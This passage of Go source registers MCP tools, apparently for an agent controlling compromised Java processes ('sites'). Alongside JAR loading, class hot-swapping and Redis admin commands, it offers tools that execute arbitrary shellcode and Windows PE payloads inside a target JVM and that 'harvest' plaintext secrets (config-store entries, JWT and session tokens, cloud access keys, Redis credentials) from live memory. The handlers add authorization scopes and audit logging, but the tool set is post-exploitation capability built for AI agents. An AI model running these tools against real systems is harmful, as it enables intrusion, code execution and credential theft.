									Summary:    "MCP JNA bridge_invoke " + key + " denied outside allowed_roots",
									TargetPath: candidate,
									Params:     map[string]any{key: candidate, "tool_action": toolAct},
									AuthScope:  &store.ActivityAuthScope{RequiredScope: reqScope, AllowedRoots: allowedRoots},
									Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
									HighRisk:   true,
								})
								return errToolResult(err), nil, nil
							}
						}
					}
				}
				resp, err := s.app.ManageJavaJNATool(ctx, actor, args.SiteID, app.JavaJNARuntimeInput{
					Action: args.Action, StagingPath: staging, Force: args.Force, ToolID: args.ToolID,
					ConsumerID: args.ConsumerID, LeaseID: args.LeaseID, ToolAction: args.ToolAction, CallArgs: args.CallArgs,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"invoke_java_native",
			"Load native shared libraries, resolve C symbols, invoke typed C-ABI functions, and manage native memory buffers via JNA inside the target JVM process. Requires native:execute authorization.",
			"java_code_exec",
			app.ScopeNativeExecute,
			[]string{"java.code_exec.native_library", "mcp.invoke_java_native"},
			func(ctx context.Context, req *mcp.CallToolRequest, args invokeJavaNativeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				libPath := strings.TrimSpace(args.Library)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "invoke_java_native", args.SiteID, libPath, app.ScopeNativeExecute)
				if denied != nil {
					return denied, nil, nil
				}
				if libPath != "" && len(allowedRoots) > 0 && javaexec.IsSharedLibraryOrPathLike(libPath) {
					if err := checkJavaExecMCPAllowedRoots(libPath, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.invoke_java_native", args.SiteID, libPath, "path_not_allowed", &store.ActivityDetails{
							Summary:    "MCP native library path denied outside allowed_roots",
							TargetPath: libPath,
							Params:     map[string]any{"library": libPath},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeNativeExecute, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
							HighRisk:   true,
						})
						return errToolResult(err), nil, nil
					}
				}
				stagingPath := strings.TrimSpace(args.StagingPath)
				if stagingPath != "" && len(allowedRoots) > 0 {
					if err := checkJavaExecMCPAllowedRoots(stagingPath, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.invoke_java_native", args.SiteID, stagingPath, "path_not_allowed", &store.ActivityDetails{
							Summary:    "MCP native staging_path denied outside allowed_roots",
							TargetPath: stagingPath,
							Params:     map[string]any{"staging_path": stagingPath},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeNativeExecute, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
							HighRisk:   true,
						})
						return errToolResult(err), nil, nil
					}
				}
				resp, err := s.app.InvokeJavaJNANative(ctx, actor, args.SiteID, app.JavaJNANativeInput{
					Action: args.Action, Library: args.Library, LibID: args.LibID, Symbol: args.Symbol,
					CallFlags: args.CallFlags, FnID: args.FnID, ReturnType: args.ReturnType, ReturnLength: args.ReturnLength,
					NativeArgs: args.Args, CaptureLastError: args.CaptureLastError, AutoInstall: args.AutoInstall,
					StagingPath: stagingPath, Size: args.Size, Wide: args.Wide,
					Value: args.Value, HandleID: args.HandleID, MemID: args.MemID, StrID: args.StrID, Address: args.Address,
					Offset: args.Offset, Length: args.Length, DataB64: args.DataB64, Hex: args.Hex,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"load_java_jar",
			"Load a JAR into the Java code execution host from target disk (<= 128 MiB) or in-memory bytes/chunks (<= 16 MiB) with Multi-Release and parent ClassLoader chaining. Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{"java.code_exec.jar_load", "mcp.load_java_jar"},
			func(ctx context.Context, req *mcp.CallToolRequest, args loadJavaJARArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				jarPath := strings.TrimSpace(args.Path)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "load_java_jar", args.SiteID, jarPath, app.ScopeCodeExecManage)
				if denied != nil {
					return denied, nil, nil
				}
				if jarPath != "" && len(allowedRoots) > 0 {
					if err := checkJavaExecMCPAllowedRoots(jarPath, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.load_java_jar", args.SiteID, jarPath, "path_not_allowed", &store.ActivityDetails{
							Summary:    "MCP JAR path denied outside allowed_roots",
							TargetPath: jarPath,
							Params:     map[string]any{"path": jarPath},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeCodeExecManage, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
							HighRisk:   true,
						})
						return errToolResult(err), nil, nil
					}
				}
				parent := mergeMCPParentSpec(args.Parent, args.ParentKind, args.ParentJarID, args.ParentJarIDs, args.ParentLoaderID)
				resp, err := s.app.LoadJavaJAR(ctx, actor, args.SiteID, app.JavaJARLoadInput{
					Action: args.Action, Path: jarPath, JarBytesB64: args.JarBytesB64, ArtifactID: args.ArtifactID,
					Label: args.Label, Parent: parent, UploadID: args.UploadID, TotalBytes: args.TotalBytes,
					SHA256: args.SHA256, ChunkB64: args.ChunkB64, TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"invoke_java_jar",
			"Invoke a method or run_main() (with TCCL switch/restore) inside a loaded JAR handle on a target JVM daemon worker thread. Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{"java.code_exec.jar_invoke", "mcp.invoke_java_jar"},
			func(ctx context.Context, req *mcp.CallToolRequest, args invokeJavaJARArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "invoke_java_jar", args.SiteID, args.JarID, app.ScopeCodeExecManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.InvokeJavaJAR(ctx, actor, args.SiteID, app.JavaJARInvokeInput{
					Action: args.Action, JarID: args.JarID, ClassName: args.ClassName, Method: args.Method,
					Args: args.Args, InvokeArgs: args.InvokeArgs, TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"unload_java_jar",
			"Unload a mounted JAR handle and close its ClassLoader resources on the Java code execution host (preserves original disk files). Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{"java.code_exec.jar_unload", "mcp.unload_java_jar"},
			func(ctx context.Context, req *mcp.CallToolRequest, args unloadJavaJARArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "unload_java_jar", args.SiteID, args.JarID, app.ScopeCodeExecManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.UnloadJavaJAR(ctx, actor, args.SiteID, app.JavaJARUnloadInput{JarID: args.JarID, Force: args.Force})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"list_java_script_plugins",
			"List saved SQLite Java scripted plugins with their argument schemas, parent ClassLoader specs, and target Java release. Requires codeexec:read authorization on a Java site.",
			"java_code_exec",
			app.ScopeCodeExecRead,
			[]string{"mcp.list_java_script_plugins"},
			func(ctx context.Context, req *mcp.CallToolRequest, args listJavaScriptPluginsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "list_java_script_plugins", args.SiteID, strings.TrimSpace(args.Query), app.ScopeCodeExecRead); denied != nil {
					return denied, nil, nil
				}
				site, err := s.app.GetSite(ctx, args.SiteID)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				if site.Runtime != "java" {
					return errToolResult(&javaexec.Error{
						Code:    "unsupported_runtime",
						Message: fmt.Sprintf("site %s runtime %q does not support Java scripted plugins", site.ID, site.Runtime),
					}), nil, nil
				}
				items, err := s.app.ListJavaScriptedPlugins(ctx, args.Query)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(map[string]any{"plugins": items}), nil
			},
		),
		newToolSpec(
			"run_java_script_plugin",
			"Execute a saved SQLite Java scripted plugin on a Java target site with schema-validated parameters, persisted parent ClassLoader binding, and optional WeakReference object handle injection. Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{"java.code_exec.script_plugin.run", "mcp.run_java_script_plugin"},
			func(ctx context.Context, req *mcp.CallToolRequest, args runJavaScriptPluginArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "run_java_script_plugin", args.SiteID, strings.TrimSpace(args.PluginID), app.ScopeCodeExecManage); denied != nil {
					return denied, nil, nil
				}
				parent := mergeMCPParentSpec(args.Parent, args.ParentKind, args.ParentJarID, args.ParentJarIDs, args.ParentLoaderID)
				resp, err := s.app.RunJavaScriptedPlugin(ctx, actor, args.SiteID, args.PluginID, app.JavaScriptedPluginRunInput{
					Params:        args.Params,
					Args:          args.Args,
					Method:        args.Method,
					Parent:        parent,
					TargetRelease: args.TargetRelease,
					ObjectHandle:  args.ObjectHandle,
					TimeoutMS:     args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"execute_native_shellcode",
			"Execute platform-matched shellcode via the isolated native helper process (default) or explicitly confirmed in_process JNA mode. Requires native:execute authorization.",
			"java_code_exec",
			app.ScopeNativeExecute,
			[]string{"java.code_exec.native_payload", "mcp.execute_native_shellcode"},
			func(ctx context.Context, req *mcp.CallToolRequest, args executeNativeShellcodeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				payloadPath := strings.TrimSpace(args.PayloadPath)
				stagingPath := strings.TrimSpace(args.StagingPath)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "execute_native_shellcode", args.SiteID, payloadPath, app.ScopeNativeExecute)
				if denied != nil {
					return denied, nil, nil
				}
				for _, p := range []struct{ key, val string }{{"payload_path", payloadPath}, {"staging_path", stagingPath}} {
					if p.val != "" && len(allowedRoots) > 0 {
						if err := checkJavaExecMCPAllowedRoots(p.val, allowedRoots); err != nil {
							s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.execute_native_shellcode", args.SiteID, p.val, "path_not_allowed", &store.ActivityDetails{
								Summary:    "MCP shellcode " + p.key + " denied outside allowed_roots",
								TargetPath: p.val,
								Params:     map[string]any{p.key: p.val},
								AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeNativeExecute, AllowedRoots: allowedRoots},
								Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
								HighRisk:   true,
							})
							return errToolResult(err), nil, nil
						}
					}
				}
				resp, err := s.app.ExecuteNativeShellcode(ctx, actor, args.SiteID, app.JavaNativeShellcodeInput{
					PayloadB64: args.PayloadB64, PayloadHex: args.PayloadHex, PayloadPath: payloadPath,
					DeclaredOS: args.DeclaredOS, DeclaredArch: args.DeclaredArch, DeclaredBits: args.DeclaredBits,
					EntryOffset: args.EntryOffset, ArgText: args.ArgText, ExecutionMode: args.ExecutionMode,
					ConfirmInProcess: args.ConfirmInProcess, StagingPath: stagingPath, TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"execute_native_pe",
			"Execute a Windows x86/x64 PE (.exe or .dll with optional export) inside the isolated Windows native helper process. Requires native:execute authorization.",
			"java_code_exec",
			app.ScopeNativeExecute,
			[]string{"java.code_exec.native_payload", "mcp.execute_native_pe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args executeNativePEArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				payloadPath := strings.TrimSpace(args.PayloadPath)
				stagingPath := strings.TrimSpace(args.StagingPath)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "execute_native_pe", args.SiteID, payloadPath, app.ScopeNativeExecute)
				if denied != nil {
					return denied, nil, nil
				}
				for _, p := range []struct{ key, val string }{{"payload_path", payloadPath}, {"staging_path", stagingPath}} {
					if p.val != "" && len(allowedRoots) > 0 {
						if err := checkJavaExecMCPAllowedRoots(p.val, allowedRoots); err != nil {
							s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.execute_native_pe", args.SiteID, p.val, "path_not_allowed", &store.ActivityDetails{
								Summary:    "MCP PE " + p.key + " denied outside allowed_roots",
								TargetPath: p.val,
								Params:     map[string]any{p.key: p.val},
								AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeNativeExecute, AllowedRoots: allowedRoots},
								Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
								HighRisk:   true,
							})
							return errToolResult(err), nil, nil
						}
					}
				}
				resp, err := s.app.ExecuteNativePE(ctx, actor, args.SiteID, app.JavaNativePEInput{
					PayloadB64: args.PayloadB64, PayloadHex: args.PayloadHex, PayloadPath: payloadPath,
					ExportName: args.ExportName, StagingPath: stagingPath, TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"inspect_java_instrumentation",
			"Inspect target JVM runtime instrumentation state (Instrumentation/JVMTI availability, channel, capabilities, and active ClassFileTransformers) without triggering disk bootstrap. Requires codeexec:read authorization.",
			"java_code_exec",
			app.ScopeCodeExecRead,
			[]string{"java.code_exec.instrument.status", "mcp.inspect_java_instrumentation"},
			func(ctx context.Context, req *mcp.CallToolRequest, args inspectJavaInstrumentationArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				staging := strings.TrimSpace(args.StagingPath)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "inspect_java_instrumentation", args.SiteID, staging, app.ScopeCodeExecRead)
				if denied != nil {
					return denied, nil, nil
				}
				if staging != "" && len(allowedRoots) > 0 {
					if err := checkJavaExecMCPAllowedRoots(staging, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.inspect_java_instrumentation", args.SiteID, staging, "path_not_allowed", &store.ActivityDetails{
							Summary:    "MCP instrumentation staging_path denied outside allowed_roots",
							TargetPath: staging,
							Params:     map[string]any{"staging_path": staging},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeCodeExecRead, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
						})
						return errToolResult(err), nil, nil
					}
				}
				resp, err := s.app.InspectJavaInstrumentation(ctx, actor, args.SiteID, app.JavaInstrumentStatusInput{StagingPath: staging})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"manage_java_instrumentation",
			"Bootstrap dual-channel JVM Instrumentation/JVMTI (attach or jvmti_jna), open JPMS modules, list/remove ClassFileTransformers, or HotSwap live classes via redefineClasses. Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{
				"java.code_exec.instrument.bootstrap",
				"java.code_exec.instrument.jpms_open",
				"java.code_exec.instrument.hotswap",
				"java.code_exec.instrument.transformers_list",
				"java.code_exec.instrument.transformers_remove",
				"mcp.manage_java_instrumentation",
			},
			func(ctx context.Context, req *mcp.CallToolRequest, args manageJavaInstrumentationArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				staging := strings.TrimSpace(args.StagingPath)
				target := staging
				if target == "" {
					target = firstNonEmptyStr(strings.TrimSpace(args.ClassName), strings.TrimSpace(args.Module), strings.TrimSpace(args.Action))
				}
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "manage_java_instrumentation", args.SiteID, target, app.ScopeCodeExecManage)
				if denied != nil {
					return denied, nil, nil
				}
				if staging != "" && len(allowedRoots) > 0 {
					if err := checkJavaExecMCPAllowedRoots(staging, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.manage_java_instrumentation", args.SiteID, staging, "path_not_allowed", &store.ActivityDetails{
							Summary:    "MCP instrumentation staging_path denied outside allowed_roots",
							TargetPath: staging,
							Params:     map[string]any{"staging_path": staging, "action": args.Action},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeCodeExecManage, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
							HighRisk:   true,
						})
						return errToolResult(err), nil, nil
					}
				}
				resp, err := s.app.ManageJavaInstrumentation(ctx, actor, args.SiteID, app.JavaInstrumentActionInput{
					Action:             args.Action,
					Channel:            args.Channel,
					StagingPath:        staging,
					Module:             args.Module,
					Package:            args.Package,
					Packages:           args.Packages,
					TargetClass:        args.TargetClass,
					ClassName:          args.ClassName,
					Name:               args.Name,
					LoaderID:           args.LoaderID,
					ClassBytesB64:      args.ClassBytesB64,
					ClassBytesHex:      args.ClassBytesHex,
					ArtifactID:         args.ArtifactID,
					TransformerHash:    args.TransformerHash,
					RetransformClasses: args.RetransformClasses,
					Force:              args.Force,
					TimeoutMS:          args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"harvest_java_secrets",
			"Harvest plaintext secrets from target JVM memory across Spring Environment, Nacos/Apollo/ConfigServer/Consul, JWT/Sa-Token, active Sessions, cloud AK/SK/STS, and Redis handles (full plaintext visibility; requires codeexec:read authorization).",
			"java_code_exec",
			app.ScopeCodeExecRead,
			[]string{"java.code_exec.secrets.scan", "mcp.harvest_java_secrets"},
			func(ctx context.Context, req *mcp.CallToolRequest, args harvestJavaSecretsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "harvest_java_secrets", args.SiteID, strings.TrimSpace(args.Filter), app.ScopeCodeExecRead); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.HarvestJavaSecrets(ctx, actor, args.SiteID, app.JavaSecretsScanInput{
					Categories: args.Categories,
					MaxItems:   args.MaxItems,
					Filter:     args.Filter,
					TimeoutMS:  args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"inspect_java_redis",
			"Execute read-only Redis inspection commands via live in-memory Redis handle reuse (RedisConnectionFactory/JedisPool/RedissonClient) or direct RESP2 socket. Rejects write/admin commands with read_only_violation. Requires codeexec:read authorization.",
			"java_code_exec",
			app.ScopeCodeExecRead,
			[]string{"java.code_exec.redis.read", "mcp.inspect_java_redis"},
			func(ctx context.Context, req *mcp.CallToolRequest, args javaRedisExecArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "inspect_java_redis", args.SiteID, strings.TrimSpace(args.Command), app.ScopeCodeExecRead); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.InspectJavaRedis(ctx, actor, args.SiteID, app.JavaRedisExecInput{
					RedisHandleID: args.RedisHandleID,
					Host:          args.Host,
					Port:          args.Port,
					Username:      args.Username,
					Password:      args.Password,
					Database:      args.Database,
					SSL:           args.SSL,
					Command:       args.Command,
					Args:          args.Args,
					TimeoutMS:     args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"exec_java_redis",
			"Execute any Redis command (including mutating and administrative commands) via live in-memory Redis handle reuse or direct RESP2 socket. Requires codeexec:manage authorization.",
			"java_code_exec",
			app.ScopeCodeExecManage,
			[]string{"java.code_exec.redis.exec", "mcp.exec_java_redis"},
			func(ctx context.Context, req *mcp.CallToolRequest, args javaRedisExecArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "exec_java_redis", args.SiteID, strings.TrimSpace(args.Command), app.ScopeCodeExecManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ExecJavaRedis(ctx, actor, args.SiteID, app.JavaRedisExecInput{
					RedisHandleID: args.RedisHandleID,
					Host:          args.Host,
					Port:          args.Port,
					Username:      args.Username,
					Password:      args.Password,
					Database:      args.Database,
					SSL:           args.SSL,
					Command:       args.Command,
					Args:          args.Args,
					TimeoutMS:     args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

type inspectJavaRuntimeArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target Java site ID (requires inspector:read authorization)"`
}

type inspectJavaThreadsArgs struct {
	SiteID        string `json:"site_id" jsonschema:"Target Java site ID (requires inspector:read authorization)"`
	Action        string `json:"action,omitempty" jsonschema:"Operation: list (default), stack, or deadlock"`
	NameContains  string `json:"name_contains,omitempty" jsonschema:"Optional substring filter on thread name for list"`
	State         string `json:"state,omitempty" jsonschema:"Optional thread state filter for list (RUNNABLE, BLOCKED, WAITING, TIMED_WAITING, NEW, TERMINATED)"`
	Daemon        *bool  `json:"daemon,omitempty" jsonschema:"Optional daemon filter for list"`
	GroupContains string `json:"group_contains,omitempty" jsonschema:"Optional thread group substring filter for list"`
	Sort          string `json:"sort,omitempty" jsonschema:"Optional sort field for list: id, name, or cpu_time"`
	Page          int    `json:"page,omitempty" jsonschema:"1-indexed page number for list"`
	PageSize      int    `json:"page_size,omitempty" jsonschema:"Page size for list (default 100, max 500)"`
	ThreadID      int64  `json:"thread_id,omitempty" jsonschema:"Target thread ID for stack"`
	ThreadName    string `json:"thread_name,omitempty" jsonschema:"Target thread name for stack when thread_id is omitted"`
	MaxFrames     int    `json:"max_frames,omitempty" jsonschema:"Max stack frames for stack/deadlock"`
	IncludeLocks  *bool  `json:"include_locks,omitempty" jsonschema:"Include lock/monitor metadata for stack"`
	IncludeStacks *bool  `json:"include_stacks,omitempty" jsonschema:"Include thread stacks in deadlock report"`
}

type interruptJavaThreadArgs struct {
	SiteID   string `json:"site_id" jsonschema:"Target Java site ID (requires inspector:manage authorization)"`
	ThreadID int64  `json:"thread_id" jsonschema:"Target thread ID to interrupt (protected/current/container threads are blocked)"`
	Reason   string `json:"reason,omitempty" jsonschema:"Optional operator reason recorded in audit history"`
}

type searchJavaObjectsArgs struct {
	SiteID             string                            `json:"site_id" jsonschema:"Target Java site ID (requires inspector:read authorization)"`
	Action             string                            `json:"action,omitempty" jsonschema:"Operation: roots (default), search, or inspect"`
	RootKind           string                            `json:"root_kind,omitempty" jsonschema:"Root kind for search/inspect: servlet_context, spring_context, thread, thread_tccl, or classloader"`
	ContextPath        string                            `json:"context_path,omitempty" jsonschema:"Optional servlet or spring context path"`
	ThreadID           int64                             `json:"thread_id,omitempty" jsonschema:"Optional thread ID for thread/thread_tccl root"`
	ThreadName         string                            `json:"thread_name,omitempty" jsonschema:"Optional thread name for thread/thread_tccl root"`
	LoaderID           string                            `json:"loader_id,omitempty" jsonschema:"Optional ClassLoader ID for classloader root"`
	ClassFilter        string                            `json:"class_filter,omitempty" jsonschema:"Class name filter for search"`
	Match              string                            `json:"match,omitempty" jsonschema:"Match mode: glob (default), contains, prefix, or exact"`
	IncludeSubtypes    bool                              `json:"include_subtypes,omitempty" jsonschema:"Match subtypes in search"`
	FieldFilter        string                            `json:"field_filter,omitempty" jsonschema:"Field name filter for search"`
	ValueFilter        string                            `json:"value_filter,omitempty" jsonschema:"Scalar field value filter for search"`
	ValueMatch         string                            `json:"value_match,omitempty" jsonschema:"Value match mode: contains (default), equals, or prefix"`
	IncludeMetaObjects bool                              `json:"include_meta_objects,omitempty" jsonschema:"Include Class/ClassLoader meta-objects in search"`
	MaxDepth           int                               `json:"max_depth,omitempty" jsonschema:"Max traversal depth for search"`
	MaxNodes           int                               `json:"max_nodes,omitempty" jsonschema:"Max visited nodes for search"`
	MaxResults         int                               `json:"max_results,omitempty" jsonschema:"Max results returned for search"`
	MaxFields          int                               `json:"max_fields,omitempty" jsonschema:"Max fields returned for inspect"`
	MaxArrayLength     int                               `json:"max_array_length,omitempty" jsonschema:"Max array elements previewed"`
	MaxStringLength    int                               `json:"max_string_length,omitempty" jsonschema:"Max string length previewed"`
	TimeoutMS          int                               `json:"timeout_ms,omitempty" jsonschema:"Traversal timeout in milliseconds"`
	Path               []javainspector.ObjectPathSegment `json:"path,omitempty" jsonschema:"Structured path segments for inspect"`
}

type searchJavaClassesArgs struct {
	SiteID         string   `json:"site_id" jsonschema:"Target Java site ID (requires inspector:read authorization)"`
	Action         string   `json:"action,omitempty" jsonschema:"Operation: search (default), info, bytecode, decompile, tamper_check, or stub_metadata"`
	Pattern        string   `json:"pattern,omitempty" jsonschema:"Class name pattern for search"`
	Match          string   `json:"match,omitempty" jsonschema:"Match mode: contains (default), exact, prefix, or glob"`
	ClassName      string   `json:"class_name,omitempty" jsonschema:"Fully qualified class name for info/bytecode/decompile/tamper_check/stub_metadata"`
	ClassNames     []string `json:"class_names,omitempty" jsonschema:"Optional list of fully qualified class names for stub_metadata"`
	LoaderID       string   `json:"loader_id,omitempty" jsonschema:"Optional ClassLoader ID disambiguator"`
	Source         string   `json:"source,omitempty" jsonschema:"Search source: all (default), loaded, observed, or classpath"`
	BytecodeSource string   `json:"bytecode_source,omitempty" jsonschema:"Bytecode source for bytecode/decompile: auto (default), memory, or disk"`
	TamperCheck    bool     `json:"tamper_check,omitempty" jsonschema:"When true, compare live JVM memory bytecode against disk bytecode (SHA-256 and CFR diff)"`
	Page           int      `json:"page,omitempty" jsonschema:"1-indexed page number for search"`
	PageSize       int      `json:"page_size,omitempty" jsonschema:"Page size for search"`
	MaxMembers     int      `json:"max_members,omitempty" jsonschema:"Max fields/methods for info"`
	MaxBytes       int      `json:"max_bytes,omitempty" jsonschema:"Max raw bytecode size in bytes for bytecode/decompile/tamper_check"`
	Offset         int      `json:"offset,omitempty" jsonschema:"Optional byte offset for chunked bytecode retrieval"`
	ChunkBytes     int      `json:"chunk_bytes,omitempty" jsonschema:"Optional chunk size in bytes (up to 196608) for chunked bytecode retrieval"`
	MaxDepth       int      `json:"max_depth,omitempty" jsonschema:"Optional superclass/interface closure depth for stub_metadata (0-2)"`
	MaxClasses     int      `json:"max_classes,omitempty" jsonschema:"Optional maximum stub classes returned for stub_metadata (1-128)"`
}

type inspectJavaClassloadersArgs struct {
	SiteID             string `json:"site_id" jsonschema:"Target Java site ID (requires inspector:read authorization)"`
	FocusLoaderID      string `json:"focus_loader_id,omitempty" jsonschema:"Optional ClassLoader ID to focus subtree"`
	IncludeURLs        *bool  `json:"include_urls,omitempty" jsonschema:"Include URLClassLoader URLs"`
	IncludeThreadRefs  *bool  `json:"include_thread_refs,omitempty" jsonschema:"Include thread TCCL references"`
	IncludeContextRefs *bool  `json:"include_context_refs,omitempty" jsonschema:"Include container context references"`
